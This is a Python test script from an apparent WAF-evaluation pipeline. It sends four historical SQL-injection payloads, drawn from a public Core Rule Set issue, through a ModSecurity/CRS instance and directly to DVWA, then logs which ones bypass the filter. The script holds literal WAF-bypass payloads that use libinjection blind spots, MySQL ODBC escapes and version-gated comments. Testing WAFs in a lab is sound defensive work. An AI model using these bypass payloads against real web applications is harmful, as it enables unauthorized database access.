"""Empirical check: do these documented historical CRS/libinjection SQLi
false-negatives (coreruleset issue #1181, reported in 2018 against CRS
v3.1.0, tested against DVWA) still work against THIS instance (CRS
v3.3.10 per your block-page logs)? Rather than assume a 2018 report still
holds, this sends each payload for real through your live harness -- both
the WAF path (does it get blocked?) and the direct/no-WAF path (does it
actually work as SQLi at all against DVWA's real backend?) -- and applies
the same three-part bypass definition classifier.py uses everywhere else
in this pipeline.

Results get logged into pipeline.db the same way orchestrator.py does
(model='historical_research', iteration=0), so metrics.py and the rest of
your analysis picks them up automatically alongside the LLM-generated
data, clearly labeled as coming from a different source.

Run with: python test_historical_bypasses.py --config config.yaml
"""

import argparse

import yaml

import db
from categories import ORACLES, is_waf_blocked
from harness import build_clients

# Source: https://github.com/coreruleset/coreruleset/issues/1181
# Techniques: the `<@` operator (not in libinjection's fingerprint
# database), MySQL's ODBC-compatibility curly-brace escape syntax
# ({fn ...}, {a 1}, {x ...}), and MySQL's version-gated inline comment
# (/*!...*/) that executes its contents only on MySQL.
HISTORICAL_PAYLOADS = [
    ("PL1", "a'+(SELECT 1)+'"),
    ("PL1", "-1' AND 2<@ UNION/*!SELECT*/1, version()'"),
    ("PL2", "-1'<@=1 OR {a 1}=1 OR '"),
    ("PL2", "-1'<@=1 OR {x (select 1)}='1"),
]


def main(cfg_path: str):
    cfg = yaml.safe_load(open(cfg_path))
    conn = db.connect(cfg["pipeline"]["db_path"])
    oracle = ORACLES["sqli"]

    print("[test] logging into DVWA on both WAF and direct paths...")
    waf_client, direct_client = build_clients(cfg)

    print(f"\n{'target PL':10s} {'payload':45s} {'waf_status':10s} {'blocked':8s} {'valid':6s} {'BYPASS':7s}")
    print("-" * 95)

    for target_pl, payload in HISTORICAL_PAYLOADS:
        waf_status, waf_body, _ = waf_client.send("sqli", payload)
        direct_status, direct_body, _ = direct_client.send("sqli", payload)

        valid_exploit = bool(oracle(payload, direct_body))
        blocked = is_waf_blocked(waf_status, waf_body)
        waf_oracle_success = bool(oracle(payload, waf_body)) if not blocked else False
        is_bypass = valid_exploit and (not blocked) and waf_oracle_success

        pid = db.insert_payload(conn, 0, "historical_research", "sqli", payload)
        db.insert_result(
            conn, payload_id=pid, iteration=0, category="sqli", model="historical_research",
            waf_status=waf_status, waf_blocked=int(blocked), waf_latency_ms=0, waf_body=waf_body,
            direct_status=direct_status, direct_latency_ms=0, direct_body=direct_body,
            valid_exploit=int(valid_exploit), waf_oracle_success=int(waf_oracle_success),
            is_bypass=int(is_bypass),
        )

        print(f"{target_pl:10s} {payload:45s} {waf_status:<10} {str(blocked):8s} "
              f"{str(valid_exploit):6s} {'YES !!' if is_bypass else 'no':7s}")

    print("\nDone. Results logged to pipeline.db (model='historical_research', iteration=0) "
          "so they show up in metrics.py alongside everything else.")


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--config", default="config.yaml")
    args = ap.parse_args()
    main(args.config)
